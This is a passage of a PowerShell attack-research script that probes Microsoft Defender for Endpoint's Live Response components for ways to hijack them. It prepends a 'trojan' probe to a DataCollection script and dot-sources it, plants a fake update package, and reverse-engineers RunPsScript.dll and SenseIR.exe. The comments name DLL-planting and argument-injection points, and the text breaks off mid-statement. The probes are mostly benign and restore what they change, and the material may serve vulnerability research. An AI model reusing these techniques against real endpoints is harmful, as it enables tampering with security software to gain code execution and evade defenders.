    # M.02 — Overwrite + trigger test (safe: prepend probe, keep original, restore after)
    Run-B64 'M02_dc_trojan_test' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$scripts = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue | Select-Object -First 1
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\dc_trojan_proof.txt"

if ($scripts) {
    $target = $scripts[0].FullName
    Write-Output "M02_TARGET=$($scripts[0].Name)"

    # Read original content
    $original = Get-Content $target -Raw
    $originalHash = (Get-FileHash $target -Algorithm SHA256).Hash
    Write-Output "M02_ORIGINAL_HASH=$originalHash"
    Write-Output "M02_ORIGINAL_SIZE=$($original.Length)"

    # Prepend our probe (safe — it just writes a proof file)
    $trojan = @"
# === EXP_TROJAN_PROBE ===
`$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
"`$ts DC_TROJAN=TRUE PID=`$PID USER=`$(whoami) SCRIPT=$($scripts[0].Name)" | Out-File '$proofFile' -Force
# === END PROBE ===

"@
    try {
        Set-Content $target ($trojan + $original) -Force
        $newHash = (Get-FileHash $target -Algorithm SHA256).Hash
        Write-Output "M02_OVERWRITE=SUCCESS"
        Write-Output "M02_NEW_HASH=$newHash"

        # Now DOT-SOURCE it to simulate what SenseIR would do
        try {
            . $target 2>$null
            Write-Output "M02_DOT_SOURCE=SUCCESS"
        } catch {
            Write-Output "M02_DOT_SOURCE_ERROR=$($_.Exception.Message)"
        }

        # Check if proof file was created
        if (Test-Path $proofFile) {
            $proof = Get-Content $proofFile -Raw
            Write-Output "M02_PROOF=$proof"
        } else {
            Write-Output "M02_PROOF=NOT_CREATED"
        }

        # RESTORE original
        Set-Content $target $original -Force
        $restoredHash = (Get-FileHash $target -Algorithm SHA256).Hash
        Write-Output "M02_RESTORED=$($restoredHash -eq $originalHash)"
    } catch {
        Write-Output "M02_OVERWRITE_FAIL=$($_.Exception.Message)"
        # Emergency restore
        try { Set-Content $target $original -Force } catch {}
    }

    # Cleanup proof
    Remove-Item $proofFile -Force -ErrorAction SilentlyContinue
} else {
    Write-Output "M02_NO_DC_SCRIPTS=TRUE"
}
'@ -Must 'M02_'

    # M.03 — Check if DataCollection scripts are re-downloaded/verified on each LR session
    Run-B64 'M03_dc_integrity' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"

# Check for any integrity/hash/manifest files alongside DC scripts
$dcDir = Get-ChildItem $dcBase -Recurse -ErrorAction SilentlyContinue
$nonPs1 = $dcDir | Where-Object { $_.Extension -ne '.ps1' }
Write-Output "DC_NON_PS1_FILES=$($nonPs1.Count)"
foreach ($f in $nonPs1) {
    Write-Output "DC_OTHER=$($f.Name)|SIZE=$($f.Length)|EXT=$($f.Extension)"
}

# Check if there's a package manifest
$manifests = $dcDir | Where-Object { $_.Name -match 'manifest|catalog|index|signature|hash|integrity' }
Write-Output "DC_MANIFEST_COUNT=$($manifests.Count)"
foreach ($m in $manifests) {
    Write-Output "DC_MANIFEST=$($m.Name)|SIZE=$($m.Length)"
    if ($m.Length -lt 10000) {
        $content = Get-Content $m.FullName -Raw -ErrorAction SilentlyContinue
        Write-Output "DC_MANIFEST_CONTENT=$($content.Substring(0, [Math]::Min(500, $content.Length)))"
    }
}

# Check if DC scripts have catalog files (.cat) for signature verification
$catFiles = Get-ChildItem $dcBase -Recurse -Filter "*.cat" -ErrorAction SilentlyContinue
Write-Output "DC_CATALOG_FILES=$($catFiles.Count)"
foreach ($c in $catFiles) {
    Write-Output "DC_CATALOG=$($c.Name)|SIZE=$($c.Length)"
}

# Are DC scripts re-extracted on each boot/LR session?
# Compare creation vs modification times
$scripts = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" | Select-Object -First 5
foreach ($s in $scripts) {
    $created = $s.CreationTime.ToString('yyyy-MM-dd HH:mm:ss')
    $modified = $s.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss')
    $same = $created -eq $modified
    Write-Output "DC_TIME=$($s.Name)|CREATED=$created|MODIFIED=$modified|UNTOUCHED=$same"
}
'@ -Must 'DC_NON_PS1|DC_MANIFEST|DC_CATALOG'
}

# ============================================================
# SECTION N: DEEP BINARY RE — RunPsScript.dll DISASSEMBLY,
# DELAY-LOAD DLLs, ETL TRACES, DATACOLLECTION PROTOCOL,
# SENSEIR COMMUNICATION, LR INTERNAL PROTOCOLS
# ============================================================
function Test-SectionN {
    Write-Host "`n================================================================"
    Write-Host 'SECTION N: DEEP BINARY RE + PROTOCOL ANALYSIS'
    Write-Host '================================================================'

    # N.01 — RunPsScript.dll: Full import table analysis (delay-load vs static)
    # Delay-loaded DLLs are loaded on first API call, not at process start
    # If we plant a DLL BEFORE the first call → our code runs
    Run-B64 'N01_delay_load_imports' @'
$files = @{
    'RunPsScript.dll' = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
    'SenseIR.exe' = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
}
foreach ($name in $files.Keys) {
    $path = $files[$name]
    $bytes = [IO.File]::ReadAllBytes($path)
    $peOff = [BitConverter]::ToInt32($bytes, 0x3C)
    $optOff = $peOff + 24
    $magic = [BitConverter]::ToUInt16($bytes, $optOff)
    $is64 = ($magic -eq 0x20B)

    # Data directory index 13 = DELAY_IMPORT_DESCRIPTOR
    $ddBase = if ($is64) { $optOff + 112 } else { $optOff + 96 }
    $numDDOff = if ($is64) { 108 } else { 92 }
    $numDD = [BitConverter]::ToUInt32($bytes, $optOff + $numDDOff)
    Write-Output "=== $name ==="
    Write-Output "NUM_DATA_DIRS=$numDD"

    # Regular imports (index 1)
    $importRVA = [BitConverter]::ToUInt32($bytes, $ddBase + 8)
    $importSize = [BitConverter]::ToUInt32($bytes, $ddBase + 12)
    Write-Output "IMPORT_RVA=$('0x{0:X}' -f $importRVA) SIZE=$importSize"

    # Delay imports (index 13)
    if ($numDD -gt 13) {
        $delayRVA = [BitConverter]::ToUInt32($bytes, $ddBase + (13*8))
        $delaySize = [BitConverter]::ToUInt32($bytes, $ddBase + (13*8) + 4)
        Write-Output "DELAY_IMPORT_RVA=$('0x{0:X}' -f $delayRVA) SIZE=$delaySize"
        if ($delayRVA -gt 0) {
            Write-Output "HAS_DELAY_LOADS=TRUE"
            # Parse delay-load DLL names from the binary
            $text = [Text.Encoding]::ASCII.GetString($bytes)
            # Delay-loaded DLLs are typically near the delay import descriptor
            $numSections = [BitConverter]::ToUInt16($bytes, $peOff + 6)
            $optHdrSize = [BitConverter]::ToUInt16($bytes, $peOff + 20)
            $secStart = $peOff + 24 + $optHdrSize
            # Convert RVA to file offset
            $dOff = -1
            for ($i = 0; $i -lt $numSections; $i++) {
                $so = $secStart + ($i * 40)
                $va = [BitConverter]::ToUInt32($bytes, $so + 12)
                $vs = [BitConverter]::ToUInt32($bytes, $so + 8)
                $ro = [BitConverter]::ToUInt32($bytes, $so + 20)
                if ($delayRVA -ge $va -and $delayRVA -lt ($va+$vs)) { $dOff = $delayRVA - $va + $ro; break }
            }
            if ($dOff -gt 0) {
                # DelayImportDescriptor is 32 bytes each (8 fields × 4 bytes)
                # Field at offset 4 is DllNameRVA
                for ($d = 0; $d -lt 20; $d++) {
                    $descOff = $dOff + ($d * 32)
                    if ($descOff + 32 -gt $bytes.Length) { break }
                    $dllNameRVA = [BitConverter]::ToUInt32($bytes, $descOff + 4)
                    if ($dllNameRVA -eq 0) { break }
                    # Convert name RVA to offset
                    $nOff = -1
                    for ($i = 0; $i -lt $numSections; $i++) {
                        $so = $secStart + ($i * 40)
                        $va = [BitConverter]::ToUInt32($bytes, $so + 12)
                        $vs = [BitConverter]::ToUInt32($bytes, $so + 8)
                        $ro = [BitConverter]::ToUInt32($bytes, $so + 20)
                        if ($dllNameRVA -ge $va -and $dllNameRVA -lt ($va+$vs)) { $nOff = $dllNameRVA - $va + $ro; break }
                    }
                    if ($nOff -gt 0) {
                        $end = $nOff; while ($end -lt $bytes.Length -and $bytes[$end] -ne 0) { $end++ }
                        $dllName = [Text.Encoding]::ASCII.GetString($bytes, $nOff, $end - $nOff)
                        $inAtp = Test-Path "C:\Program Files\Windows Defender Advanced Threat Protection\$dllName"
                        $inSys32 = Test-Path "C:\Windows\System32\$dllName"
                        Write-Output "DELAY_DLL=$dllName|IN_ATP=$inAtp|IN_SYS32=$inSys32"
                    }
                }
            }
        } else {
            Write-Output "HAS_DELAY_LOADS=FALSE"
        }
    } else {
        Write-Output "NO_DELAY_IMPORT_DIR"
    }
}
'@ -Must 'DELAY_'

    # N.02 — RunPsScript.dll: Extract the EXACT wrapper template string with format placeholders
    # This is the template that constructs the PowerShell command line
    # Finding {0}, {1} etc. tells us WHERE Args is injected
    Run-B64 'N02_wrapper_disasm' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)

# Extract ALL UTF-16 strings > 50 chars (the wrapper template is long)
$results = @()
$i = 0
while ($i -lt $bytes.Length - 4) {
    # Check for UTF-16 printable chars (low byte printable, high byte 0x00)
    if ($bytes[$i] -ge 0x20 -and $bytes[$i] -le 0x7E -and $bytes[$i+1] -eq 0) {
        $start = $i
        $str = ""
        while ($i -lt $bytes.Length - 1 -and $bytes[$i] -ge 0x20 -and $bytes[$i] -le 0x7E -and $bytes[$i+1] -eq 0) {
            $str += [char]$bytes[$i]
            $i += 2
        }
        if ($str.Length -ge 50) {
            $results += @{ Offset = $start; Length = $str.Length; Text = $str }
        }
    } else {
        $i += 2
    }
}

Write-Output "LONG_STRINGS_FOUND=$($results.Count)"

# Find the wrapper template (contains PowerShell command construction)
foreach ($r in $results) {
    $t = $r.Text
    if ($t -match 'ExecutionPolicy|powershell|Transcript|LanguageMode|chcp|ScriptBlock|NoProfile|NonInteractive') {
        Write-Output "WRAPPER_OFFSET=$('0x{0:X}' -f $r.Offset)"
        # Output in chunks to avoid truncation
        for ($c = 0; $c -lt $t.Length; $c += 200) {
            $chunk = $t.Substring($c, [Math]::Min(200, $t.Length - $c))
            Write-Output "WRAPPER_CHUNK=$chunk"
        }
    }
    # Find format strings with {0} {1} etc — these are parameter injection points
    if ($t -match '\{[0-9]\}' -and $t.Length -gt 30) {
        Write-Output "FMT_STRING_OFFSET=$('0x{0:X}' -f $r.Offset)"
        Write-Output "FMT_STRING=$t"
    }
}

# Search for Args/ScriptArgs/Parameters handling
foreach ($r in $results) {
    if ($r.Text -match 'Args|ScriptArgs|param|argument' -and $r.Text.Length -gt 20) {
        Write-Output "ARGS_REF=$($r.Text)"
    }
}
'@ -Must 'LONG_STRINGS|WRAPPER_'

    # N.03 — ETL trace parsing: read SenseIR's internal debug logs
    Run-B64 'N03_etl_traces' @'
$etlDirs = @(
    "C:\ProgramData\Microsoft\SENSE\Services",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp",
    "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection"
)

Write-Output "=== ETL_FILES ==="
foreach ($d in $etlDirs) {
    $etls = Get-ChildItem $d -Filter "*.etl" -ErrorAction SilentlyContinue -Recurse
    foreach ($e in $etls) {
        $canRead = $false; $canWrite = $false
        try { $s = [IO.File]::Open($e.FullName,'Open','Read','ReadWrite'); $canRead=$true; $s.Close() } catch {}
        try { $s = [IO.File]::Open($e.FullName,'Open','ReadWrite','ReadWrite'); $canWrite=$true; $s.Close() } catch {}
        Write-Output "ETL=$($e.FullName)|SIZE=$([Math]::Round($e.Length/1KB))KB|READ=$canRead|WRITE=$canWrite|MOD=$($e.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'))"
    }
}

# Try to read ETL with Get-WinEvent (converts binary ETL to readable events)
Write-Output "=== ETL_EVENTS ==="
$etlFiles = Get-ChildItem "C:\ProgramData\Microsoft\SENSE\Services" -Filter "senseir_*.etl" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 2
foreach ($etl in $etlFiles) {
    try {
        $events = Get-WinEvent -Path $etl.FullName -MaxEvents 30 -ErrorAction Stop
        Write-Output "ETL_FILE=$($etl.Name)|EVENTS=$($events.Count)"
        foreach ($ev in ($events | Select-Object -First 15)) {
            $msg = ($ev.Message -replace "`r`n"," " -replace "`n"," ").Substring(0, [Math]::Min(200, $ev.Message.Length))
            Write-Output "EVT=$($ev.TimeCreated.ToString('HH:mm:ss'))|ID=$($ev.Id)|LVL=$($ev.Level)|TASK=$($ev.Task)|MSG=$msg"
        }
    } catch {
        Write-Output "ETL_PARSE_FAIL=$($etl.Name)|ERR=$($_.Exception.Message)"
        # Fallback: raw byte scan for readable strings
        try {
            $rawBytes = [IO.File]::ReadAllBytes($etl.FullName)
            $rawStr = [Text.Encoding]::Unicode.GetString($rawBytes)
            $interesting = [regex]::Matches($rawStr, '(Script|RunPs|LiveResponse|Download|Library|Execute|Args|Command|Error|Fail)[^\x00-\x1F]{5,100}')
            Write-Output "ETL_RAW_STRINGS=$($interesting.Count)"
            foreach ($m in ($interesting | Select-Object -First 20)) {
                Write-Output "ETL_STR=$($m.Value.Substring(0, [Math]::Min(150, $m.Value.Length)))"
            }
        } catch { Write-Output "ETL_RAW_FAIL=$($_.Exception.Message)" }
    }
}

# Also check CSV/TXT summary files
$csvFiles = Get-ChildItem "C:\ProgramData\Microsoft\SENSE" -Recurse -Include "*.csv","*.txt","*.log" -ErrorAction SilentlyContinue | Select-Object -First 10
foreach ($c in $csvFiles) {
    $canRead = $false
    try { Get-Content $c.FullName -TotalCount 1 -ErrorAction Stop | Out-Null; $canRead = $true } catch {}
    Write-Output "SENSE_FILE=$($c.FullName)|SIZE=$([Math]::Round($c.Length/1KB))KB|READ=$canRead"
    if ($canRead -and $c.Length -lt 50000) {
        $head = Get-Content $c.FullName -TotalCount 5 -ErrorAction SilentlyContinue
        foreach ($line in $head) { Write-Output "SENSE_LINE=$($line.Substring(0, [Math]::Min(200, $line.Length)))" }
    }
}
'@ -Must 'ETL_|SENSE_'

    # N.04 — SenseIR CnC communication protocol RE
    # Dump network-related strings from SenseIR.exe to understand how it talks to the cloud
    Run-B64 'N04_cnc_protocol' @'
$senseExe = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
$bytes = [IO.File]::ReadAllBytes($senseExe)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)

Write-Output "=== CNC_URLS ==="
# Find all URL patterns
$urls = [regex]::Matches(($ascii + $utf16), 'https?://[^\x00-\x1F\x7F"''<>\s]{10,200}')
$uniqueUrls = $urls | ForEach-Object { $_.Value } | Sort-Object -Unique
foreach ($u in ($uniqueUrls | Select-Object -First 30)) {
    Write-Output "CNC_URL=$u"
}

Write-Output "=== CNC_HEADERS ==="
# HTTP headers used in communication
$headerPatterns = @('Content-Type','Authorization','Bearer','X-','User-Agent','Accept','api-version',
    'ocp-','x-ms-','client-request-id','MachineId','OrgId','SenseId')
foreach ($h in $headerPatterns) {
    $m = [regex]::Matches($utf16, "$h[^\x00-\x1F]{0,80}", 'IgnoreCase')
    foreach ($match in ($m | Select-Object -First 3)) {
        Write-Output "HDR=$($match.Value.Substring(0, [Math]::Min(120, $match.Value.Length)))"
    }
}

Write-Output "=== CNC_ENDPOINTS ==="
# API endpoint paths
$apiPaths = [regex]::Matches($utf16, '/[a-zA-Z]+(/[a-zA-Z0-9_\{\}]+){1,5}')
$uniquePaths = $apiPaths | ForEach-Object { $_.Value } | Sort-Object -Unique
foreach ($p in ($uniquePaths | Select-Object -First 30)) {
    Write-Output "ENDPOINT=$p"
}

Write-Output "=== CNC_COMMANDS ==="
# Internal command/action type strings
$cmdPatterns = @('RunScript','PutFile','GetFile','Cancel','Start','Stop','Collect',
    'LiveResponse','MachineAction','Remediate','Isolate','Restrict',
    'RunPsScript','DownloadScript','UploadResult','ResultReady')
foreach ($c in $cmdPatterns) {
    $m = [regex]::Matches($utf16, "$c[^\x00-\x1F]{0,50}", 'IgnoreCase')
    if ($m.Count -gt 0) { Write-Output "CMD=$c ($($m.Count)x)|CTX=$($m[0].Value.Substring(0, [Math]::Min(80, $m[0].Value.Length)))" }
}
'@ -Must 'CNC_'

    # N.05 — DataCollection package structure + update mechanism
    # How are DC scripts delivered? Can we intercept or replace the package?
    Run-B64 'N05_dc_package_re' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"

Write-Output "=== DC_PACKAGE_STRUCTURE ==="
# List ALL files (not just .ps1) in DataCollection
$allFiles = Get-ChildItem $dcBase -Recurse -ErrorAction SilentlyContinue
Write-Output "DC_ALL_FILES=$($allFiles.Count)"
foreach ($f in $allFiles) {
    $rel = $f.FullName.Replace($dcBase, '').TrimStart('\')
    $hash = ''
    try { $hash = (Get-FileHash $f.FullName -Algorithm SHA256 -ErrorAction Stop).Hash.Substring(0,16) } catch {}
    Write-Output "DC_FILE=$rel|SIZE=$($f.Length)|EXT=$($f.Extension)|HASH=$hash|CREATED=$($f.CreationTime.ToString('yyyy-MM-dd HH:mm:ss'))|MODIFIED=$($f.LastWriteTime.ToString('yyyy-MM-dd HH:mm:ss'))"
}

# Check the package directory name — it contains version info
$packageDirs = Get-ChildItem $dcBase -Directory -ErrorAction SilentlyContinue
foreach ($pd in $packageDirs) {
    Write-Output "DC_PACKAGE=$($pd.Name)"
    # Parse version from directory name (format: build.version.0.version-hash)
    if ($pd.Name -match '(\d+)\.(\d+)\.(\d+)\.(\d+)-([a-f0-9]+)') {
        Write-Output "DC_BUILD=$($Matches[1])"
        Write-Output "DC_VER1=$($Matches[2])"
        Write-Output "DC_VER2=$($Matches[4])"
        Write-Output "DC_HASH=$($Matches[5])"
    }
}

# Check for package catalog/signature files
$sigFiles = Get-ChildItem $dcBase -Recurse -Include "*.cat","*.sig","*.p7s","*.p7b","*.cer","*.crt" -ErrorAction SilentlyContinue
Write-Output "DC_SIG_FILES=$($sigFiles.Count)"
foreach ($s in $sigFiles) { Write-Output "DC_SIG=$($s.Name)|SIZE=$($s.Length)" }

# Can we create a new package directory? (fake update)
$fakeDir = Join-Path $dcBase "99999.99999.0.99999-deadbeef"
try {
    New-Item $fakeDir -ItemType Directory -Force | Out-Null
    Write-Output "DC_FAKE_PACKAGE=CREATED"
    # Can we write scripts into it?
    $fakeScript = Join-Path $fakeDir "fake_collector.ps1"
    Set-Content $fakeScript 'Write-Output "FAKE_DC=TRUE"' -Force
    Write-Output "DC_FAKE_SCRIPT=WRITTEN"
    # Cleanup
    Remove-Item $fakeDir -Recurse -Force
    Write-Output "DC_FAKE_CLEANUP=OK"
} catch {
    Write-Output "DC_FAKE_PACKAGE=FAIL:$($_.Exception.Message)"
}
'@ -Must 'DC_PACKAGE'

    # N.06 — RunPsScript.dll: Argument sanitization analysis
    # Search for any escaping/sanitization functions applied to Args
    Run-B64 'N06_args_sanitization' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)
$ascii = [Text.Encoding]::ASCII.GetString($bytes)

Write-Output "=== SANITIZATION_CHECK ==="
# Look for any escaping-related strings
$sanitizePatterns = @(
    'escape','sanitize','encode','replace','strip','filter','validate','clean',
    'inject','dangerous','forbidden','blocked','invalid','illegal',
    'single.?quote','double.?quote','semicolon','pipe','ampersand',
    'special.?char','meta.?char','shell.?escape','param.?escape',
    'EscapeArgument','EscapeString','SafeString','SanitizeInput',
    'StringReplace','StringBuilder','Regex','Replace\('
)
foreach ($p in $sanitizePatterns) {
    $m = [regex]::Matches($utf16, $p, 'IgnoreCase')
    $m2 = [regex]::Matches($ascii, $p, 'IgnoreCase')
    $total = $m.Count + $m2.Count
    if ($total -gt 0) {
        Write-Output "SANITIZE=$p ($total matches)"
        # Show context
        $match = if ($m.Count -gt 0) { $m[0] } else { $m2[0] }
        $idx = $match.Index
        $src = if ($m.Count -gt 0) { $utf16 } else { $ascii }
        $s = [Math]::Max(0, $idx - 30)
        $e = [Math]::Min($src.Length, $idx + $match.Length + 50)
        $ctx = $src.Substring($s, $e - $s) -replace '[^\x20-\x7E]','.'
        Write-Output "SANITIZE_CTX=$ctx"
    }
}

# Specifically check for PowerShell escape patterns
Write-Output "=== PS_ESCAPE_PATTERNS ==="
$psEscapes = @('-replace','[regex]::Escape','EscapeSingleQuoted','EscapeDoubleQuoted',
    "''","``",'`$','`"',"''",'\"','\\;','\\|','\\&')
foreach ($pe in $psEscapes) {
    $m = [regex]::Matches($utf16, [regex]::Escape($pe), 'IgnoreCase')
    if ($m.Count -gt 0) { Write-Output "PS_ESC=$pe ($($m.Count)x)" }
}

# Check for any string building around the command line construction
Write-Output "=== CMD_BUILD_PATTERNS ==="
$buildPatterns = @('wcscat','wcscpy','wcslen','swprintf','StringCchCat','StringCchPrintf',
    'StringCbCat','StringCbPrintf','lstrcatW','wsprintfW','_snwprintf',
    'FormatMessage','CommandLine','CreateProcess','ShellExecute')
foreach ($bp in $buildPatterns) {
    $m = [regex]::Matches($ascii, $bp, 'IgnoreCase')
    if ($m.Count -gt 0) { Write-Output "CMD_BUILD=$bp ($($m.Count)x)" }
}
'@ -Must 'SANITIZATION_CHECK|PS_ESCAPE|CMD_BUILD'

    # N.07 — SenseIR.exe: Full debug symbol and error message extraction
    # Error messages reveal internal function names and control flow
    Run-B64 'N07_senseir_errors' @'
$senseExe = "C:\Program Files\Windows Defender Advanced Threat Protection\SenseIR.exe"
$bytes = [IO.File]::ReadAllBytes($senseExe)
$utf16 = [Text.Encoding]::Unicode.GetString($bytes)

Write-Output "=== ERROR_MESSAGES ==="
# Find error/warning/failure messages (they reveal internal logic)
$errors = [regex]::Matches($utf16, '(Error|Failed|Cannot|Unable|Invalid|Unexpected|Exception|Warning|Critical)[^\x00-\x1F]{5,150}', 'IgnoreCase')
$unique = $errors | ForEach-Object { $_.Value } | Sort-Object -Unique
foreach ($e in ($unique | Select-Object -First 40)) {
    Write-Output "ERR=$($e.Substring(0, [Math]::Min(150, $e.Length)))"
}

Write-Output "=== FUNCTION_NAMES ==="
# C++ mangled names or function-like patterns (reveal internal API)
$funcNames = [regex]::Matches($utf16, '(Get|Set|Create|Open|Close|Read|Write|Download|Upload|Execute|Run|Parse|Validate|Check|Send|Receive|Process|Handle)[A-Z][a-zA-Z0-9_]{3,40}')
$uniqueFuncs = $funcNames | ForEach-Object { $_.Value } | Sort-Object -Unique
foreach ($f in ($uniqueFuncs | Select-Object -First 50)) {
    Write-Output "FUNC=$f"
}

Write-Output "=== LIVE_RESPONSE_INTERNALS ==="
# Strings specifically related to LR operation
$lrPatterns = @('LiveResponse','MachineAction','RunScript','PutFile','GetFile',
    'ScriptName','ScriptArgs','FileName','FileContent','FileUri',
    'SessionId','CommandId','ActionId','RequestId','CorrelationId',
    'Succeeded','Failed','Cancelled','InProgress','Pending','TimeOut',
    'script_output','script_errors','exit_code','command_status')
foreach ($p in $lrPatterns) {
    $m = [regex]::Matches($utf16, "$p[^\x00-\x1F]{0,80}", 'IgnoreCase')
    if ($m.Count -gt 0) {
        Write-Output "LR_INT=$p ($($m.Count)x)"
        foreach ($match in ($m | Select-Object -First 3)) {
            Write-Output "LR_CTX=$($match.Value.Substring(0, [Math]::Min(120, $match.Value.Length)))"
        }
    }
}
'@ -Must 'ERROR_MESSAGES|FUNCTION_NAMES|LIVE_RESPONSE'

    # N.08 — RunPsScript.dll: Memory layout and code section analysis
    # Identify where the wrapper construction code lives for targeted analysis
    Run-B64 'N08_code_sections' @'
$dllPath = "C:\Program Files\Windows Defender Advanced Threat Protection\RunPsScript.dll"
$bytes = [IO.File]::ReadAllBytes($dllPath)
$peOff = [BitConverter]::ToInt32($bytes, 0x3C)
$numSections = [BitConverter]::ToUInt16($bytes, $peOff + 6)
$optHdrSize = [BitConverter]::ToUInt16($bytes, $peOff + 20)
$secStart = $peOff + 24 + $optHdrSize

Write-Output "=== PE_SECTIONS ==="
for ($i = 0; $i -lt $numSections; $i++) {
    $so = $secStart + ($i * 40)
    $nameBytes = $bytes[$so..($so+7)]
    $secName = [Text.Encoding]::ASCII.GetString($nameBytes).TrimEnd("`0")
    $vsize = [BitConverter]::ToUInt32($bytes, $so + 8)
    $vaddr = [BitConverter]::ToUInt32($bytes, $so + 12)
    $rawSize = [BitConverter]::ToUInt32($bytes, $so + 16)
    $rawOff = [BitConverter]::ToUInt32($bytes, $so + 20)
    $chars = [BitConverter]::ToUInt32($bytes, $so + 36)
    $flags = @()
    if ($chars -band 0x20000000) { $flags += 'EXEC' }
    if ($chars -band 0x40000000) { $flags += 'READ' }
    if ($chars -band 0x80000000) { $flags += 'WRITE' }
    if ($chars -band 0x20) { $flags += 'CODE' }
    if ($chars -band 0x40) { $flags += 'IDATA' }
    if ($chars -band 0x80) { $flags += 'UDATA' }
    Write-Output "SEC=$secName|VA=$('0x{0:X}' -f $vaddr)|VSIZE=$('0x{0:X}' -f $vsize)|RAW=$('0x{0:X}' -f $rawOff)|RAWSZ=$('0x{0:X}' -f $rawSize)|FLAGS=$($flags -join ',')"
}

# Check for .pdata (exception handling) — reveals function boundaries
$optOff = $peOff + 24
$is64 = ([BitConverter]::ToUInt16($bytes, $optOff) -eq 0x20B)
$ddBase = if ($is64) { $optOff + 112 } else { $optOff + 96 }
$exceptRVA = [BitConverter]::ToUInt32($bytes, $ddBase + (3*8))  # index 3 = EXCEPTION
$exceptSize = [BitConverter]::ToUInt32($bytes, $ddBase + (3*8) + 4)
$numFunctions = $exceptSize / 12  # RUNTIME_FUNCTION is 12 bytes
Write-Output "EXCEPTION_TABLE_RVA=$('0x{0:X}' -f $exceptRVA) SIZE=$exceptSize"
Write-Output "FUNCTION_COUNT_ESTIMATE=$([Math]::Floor($numFunctions))"

# .rsrc section for embedded resources
$rsrcRVA = [BitConverter]::ToUInt32($bytes, $ddBase + (2*8))  # index 2 = RESOURCE
$rsrcSize = [BitConverter]::ToUInt32($bytes, $ddBase + (2*8) + 4)
Write-Output "RESOURCE_RVA=$('0x{0:X}' -f $rsrcRVA) SIZE=$rsrcSize"

# Check for .reloc (relocation — needed for ASLR analysis)
$relocRVA = [BitConverter]::ToUInt32($bytes, $ddBase + (5*8))  # index 5 = BASERELOC
$relocSize = [BitConverter]::ToUInt32($bytes, $ddBase + (5*8) + 4)
Write-Output "RELOC_RVA=$('0x{0:X}' -f $relocRVA) SIZE=$relocSize"

# DLL characteristics (ASLR, DEP, CFG etc)
$dllCharsOff = if ($is64) { 70 } else { 66 }
$dllChars = [BitConverter]::ToUInt16($bytes, $optOff + $dllCharsOff)
$secFlags = @()
if ($dllChars -band 0x0040) { $secFlags += 'DYNAMIC_BASE(ASLR)' }
if ($dllChars -band 0x0100) { $secFlags += 'NX_COMPAT(DEP)' }
if ($dllChars -band 0x4000) { $secFlags += 'GUARD_CF(CFG)' }
if ($dllChars -band 0x0020) { $secFlags += 'HIGH_ENTROPY_VA' }
if ($dllChars -band 0x0400) { $secFlags += 'NO_SEH' }
Write-Output "DLL_CHARACTERISTICS=$('0x{0:X4}' -f $dllChars) [$($secFlags -join ', ')]"
'@ -Must 'PE_SECTIONS'

    # N.09 — SenseIR ETW provider registration + tracing channels
    Run-B64 'N09_etw_providers' @'
# Find ETW providers related to SenseIR / MDE / Defender ATP
Write-Output "=== ETW_PROVIDERS ==="
$allProviders = Get-WinEvent -ListProvider * -ErrorAction SilentlyContinue
$providers = $allProviders | Where-Object { $_.Name -match 'Sense|DefenderATP|LiveResponse|WDATP|WindowsDefenderATP' }
Write-Output "PROVIDERS_FOUND=$($providers.Count)"
foreach ($p in $providers) {
    Write-Output "PROV=$($p.Name)|GUID=$($p.Id)"
    foreach ($e in ($p.Events | Select-Object -First 3)) {
        $desc = if ($e.Description) { $e.Description -replace "`n",' ' } else { '' }
        Write-Output "  EVT_ID=$($e.Id)|DESC=$($desc.Substring(0,[Math]::Min(100,$desc.Length)))"
    }
}

# Active ETW sessions
$sessions = Get-WinEvent -ListLog "*" -ErrorAction SilentlyContinue | Where-Object { $_.LogName -match 'Sense|Defender|ATP|LiveResponse' }
foreach ($s in $sessions) {
    Write-Output "LOG=$($s.LogName)|RECORDS=$($s.RecordCount)|ENABLED=$($s.IsEnabled)|SIZE=$([Math]::Round($s.MaximumSizeInBytes/1MB))MB"
}

# Can we start our OWN ETW trace on SenseIR?
# This would capture internal events as they happen
Write-Output "=== SELF_TRACE ==="
try {
    # Check if we can read the operational log
    $recent = Get-WinEvent -LogName "Microsoft-Windows-SENSE/Operational" -MaxEvents 10 -ErrorAction Stop
    Write-Output "SENSE_LOG_READABLE=TRUE EVENTS=$($recent.Count)"
    foreach ($e in $recent) {
        Write-Output "SENSE_EVT=$($e.TimeCreated.ToString('HH:mm:ss'))|ID=$($e.Id)|MSG=$($e.Message.Substring(0, [Math]::Min(150, $e.Message.Length)) -replace "`n",' ')"
    }
} catch {
    Write-Output "SENSE_LOG_ERR=$($_.Exception.Message)"
}

# Check for SenseIR debug logging
$debugKeys = @(
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection',
    'HKLM:\SOFTWARE\Microsoft\Windows Advanced Threat Protection\Debug',
    'HKLM:\SOFTWARE\Microsoft\Windows Defender Advanced Threat Protection',
    'HKLM:\SOFTWARE\Policies\Microsoft\Windows Advanced Threat Protection'
)
foreach ($k in $debugKeys) {
    if (Test-Path $k) {
        $props = Get-ItemProperty $k -ErrorAction SilentlyContinue
        Write-Output "REG_KEY=$k"
        $props.PSObject.Properties | Where-Object { $_.Name -notmatch '^PS' } | ForEach-Object {
